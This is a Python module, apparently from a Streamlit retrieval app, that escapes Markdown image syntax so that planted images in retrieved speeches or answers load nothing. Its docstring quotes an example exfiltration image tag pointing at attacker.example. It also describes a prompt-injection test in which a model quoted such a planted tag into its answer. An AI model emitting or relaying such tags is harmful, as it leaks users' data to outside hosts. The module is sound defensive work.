"""Showing answers and retrieved speeches in the app without running markup planted in them.

Retrieved speeches are untrusted text: whoever can get words into the archive (or into any
document the assistant reads) controls them. Streamlit's `st.markdown` renders Markdown images,
so a speech holding `![x](https://attacker.example/log?q=...)` would make the reader's browser
fetch that URL as soon as the sources panel opens, and so would an answer that quotes it. A
prompt-injection test (parlaguard, end-to-end run 3) planted exactly such a tag, and an
open-weight model quoted it into its answer.

So the app shows speech text with `st.text` (no Markdown at all) and passes answers through
`neutralize_images` before `st.markdown`: answers keep their bold, lists and [n] citations, but
an image becomes literal text. Links stay clickable; they load nothing until the user clicks.
"""
from __future__ import annotations

import re

# "![" opens every Markdown image form: inline ![alt](url), reference ![alt][ref] and shortcut
# ![alt] with a [alt]: url definition elsewhere. Escaping the bracket makes all three plain text.
IMAGE_OPEN_RE = re.compile(r"!\[")


def neutralize_images(markdown: str) -> str:
    """The same Markdown with every image turned into literal text (`![` -> `!\\[`).

    Inside a code span the backslash shows; images in code spans are rare in answers, and
    showing a stray backslash is the safe side of that trade.
    """
    return IMAGE_OPEN_RE.sub(r"!\\[", markdown)
